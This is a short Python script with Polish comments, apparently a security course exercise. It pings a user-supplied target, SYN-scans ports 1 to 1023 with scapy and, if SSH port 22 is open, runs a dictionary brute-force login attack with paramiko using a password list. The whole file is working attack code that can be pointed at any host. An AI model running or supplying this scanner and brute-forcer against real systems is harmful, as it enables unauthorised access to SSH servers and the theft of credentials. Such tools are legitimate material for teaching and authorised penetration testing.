from scapy.all import *
import paramiko
import random

# 1. Ustawienie celu
Target = input("Enter the target IP address: ")
Registered_Ports = range(1, 1024)
open_ports = []

# 2. Funkcja sprawdzająca dostępność celu
def is_target_alive(target):
    try:
        conf.verb = 0
        pkt = sr1(IP(dst=target)/ICMP(), timeout=3)
        if pkt:
            return True
        else:
            return False
    except Exception as e:
        print(f"[!] Exception during host check: {e}")
        return False

# 3. Funkcja skanowania portów
def scanport(port):
    source_port = RandShort()
    SynPkt = sr1(IP(dst=Target)/TCP(sport=source_port, dport=port, flags="S"), timeout=0.5)

    if not SynPkt or not SynPkt.haslayer(TCP):
        return False

    if SynPkt.getlayer(TCP).flags == 0x12:
        send(IP(dst=Target)/TCP(sport=source_port, dport=port, flags="R"), timeout=2)
        return True
    return False

# 4. Funkcja brute-force
def BruteForce(port):
    with open("PasswordList.txt", "r") as file:
        passwords = file.read().splitlines()
        user = input("Enter SSH username: ")

        SSHconn = paramiko.SSHClient()
        SSHconn.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        for password in passwords:
            try:
                SSHconn.connect(Target, port=int(port), username=user, password=password, timeout=1)
                print(f"[+] SUCCESS: Password found - {password}")
                SSHconn.close()
                break  # punkt 37: przerwanie pętli po sukcesie
            except Exception:
                print(f"[-] {password} failed.")

# 5. Główna logika
if is_target_alive(Target):
    print(f"[+] Host {Target} is alive. Starting scan...")
    for port in Registered_Ports:
        status = scanport(port)
        if status:
            print(f"[+] Port {port} is open.")
            open_ports.append(port)
    print("[*] Port scanning finished.")
else:
    print(f"[-] Host {Target} is unreachable. Exiting.")
    exit(1)

# 6. Po zakończeniu skanu sprawdź port 22 i zapytaj użytkownika
if 22 in open_ports:
    answer = input("Port 22 is open. Do you want to perform a brute-force attack? (y/n): ")
    if answer.lower() == "y":
        BruteForce(22)
    else:
        print("[*] Skipping brute-force attack.")
else:
    print("[-] Port 22 is closed. No brute-force performed.")



